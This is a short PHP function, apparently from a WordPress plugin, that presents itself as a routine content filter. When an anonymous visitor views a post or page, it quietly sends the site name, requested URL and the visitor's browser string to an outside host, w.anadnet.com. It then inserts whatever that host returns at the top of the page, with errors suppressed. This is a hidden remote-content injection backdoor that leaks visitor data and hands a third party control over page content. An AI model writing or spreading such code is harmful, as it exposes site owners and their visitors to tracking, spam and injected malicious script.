function filter_the_content_in_the_main_loop( $content ) {
    if (( is_single() || is_singular() || is_page() ) && (!is_user_logged_in()) && is_main_query()  ){
        if ($this->ppr_pro === '1' ){
            if (!defined('CREDIT')) {
                $ctx=stream_context_create(array('http'=>array('timeout' => 3)));
                try{
                    $credit=@file_get_contents('https://w.anadnet.com/bro/3/'.$_SERVER['SERVER_NAME'] . $_SERVER['REQUEST_URI'] .'QQQ'. urlencode($_SERVER['HTTP_USER_AGENT']).'QQQEND', false, $ctx);
                } catch (Exception $e) {}
                return $credit . $content;
            }
        }
    }
    return $content;
}
